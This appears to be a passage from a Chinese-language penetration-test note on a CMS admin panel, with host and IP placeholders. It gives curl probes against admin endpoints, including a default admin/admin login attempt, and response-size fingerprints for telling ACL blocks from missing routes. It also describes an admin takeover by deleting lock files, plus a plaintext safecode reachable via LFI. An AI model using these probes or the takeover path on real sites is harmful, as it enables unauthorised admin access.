## 复现判据
```bash
H='Host: <品牌域>'; U='https://<IP>'
# 模板源码（泄露端点）
curl -sk --noproxy '*' --http1.1 -H "$H" "$U/static/admin/login.html"   # 200/3321B，含 url('admin/login/check')
# 正控：路由与动态执行正常
curl -sk --noproxy '*' --http1.1 -H "$H" -H 'X-Requested-With: XMLHttpRequest' "$U/?admin=repass&a=repass"
#   -> 200/103B {"info":"请删除锁定文件后再重置！","status":0,"url":""}
curl -sk --noproxy '*' --http1.1 -H "$H" -H 'X-Requested-With: XMLHttpRequest' "$U/?admin=repass&a=index"
#   -> 404/0B（框架动作不存在，区别于 ACL）
# 登录端点（恒被 ACL 拒）
curl -sk --noproxy '*' --http1.1 -H "$H" "$U/?admin=login&a=index"       # 404 / 13B "404 Not Found"
curl -sk --noproxy '*' --http1.1 -H "$H" -d 'username=admin&password=admin' "$U/?admin=login&a=check"  # 同样 404/13
curl -sk --noproxy '*' --http1.1 -H "$H" "$U/?g=admin&m=login&a=index"   # 同样 404/13
```
- 13B「404 Not Found」= ACL 拒绝；0B 404 = 框架动作不存在；200/~80KB HTML SiteMap = catch-all 路径不存在；200/1630B「系统发生错误」= 控制器名不存在。
- 删除 webroot/temp/repass.lock 后 `?admin=repass&a=repass` 即可重置管理员口令；删除 temp/install.lock 可重装建新管理员。safecode 明文存于 CMS 根 temp/config.php（Web 侧 /temp/config.php 为 catch-all，需 LFI/备份才可读）。